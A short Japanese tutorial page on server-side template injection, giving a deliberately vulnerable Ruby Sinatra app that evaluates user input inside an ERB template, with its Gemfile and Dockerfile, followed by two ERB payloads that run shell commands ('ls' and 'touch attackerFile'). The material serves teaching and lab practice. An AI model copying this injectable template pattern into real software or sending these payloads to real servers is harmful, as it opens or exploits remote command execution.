# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（ruby erb）

### web.rb

```
require "sinatra"
require 'erb'

set :port,5081
set :bind, '0.0.0.0'

def getHTML(name)
    text = '<!DOCTYPE html><html><body>
    <form action="/" method="post">
      First name:<br>
      <input type="text" name="name" value="">
      <input type="submit" value="Submit">
    </form><h2>Hello '+name+'</h2></body></html>'

    template = ERB.new(text)
    return template.result(binding)
end

get "/" do
  name =""
  if(params["name"]!= nil)
    name =params['name']
  end
  getHTML(name)
end

post "/" do
  name =""
  if(params["name"]!= nil)
    name =params['name']
  end
  getHTML(name)
end

```

### Gemfile

```
source "http://rubygems.org"
gem "sinatra"
```

### Dockerfile

```
FROM ruby:2.3

COPY src/ /home
RUN cd /home; bundle install
```

## 攻撃する方法

`<%=%x(ls )%>`

`<%=system( "touch attackerFile" )%>`


https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/ruby/ERB

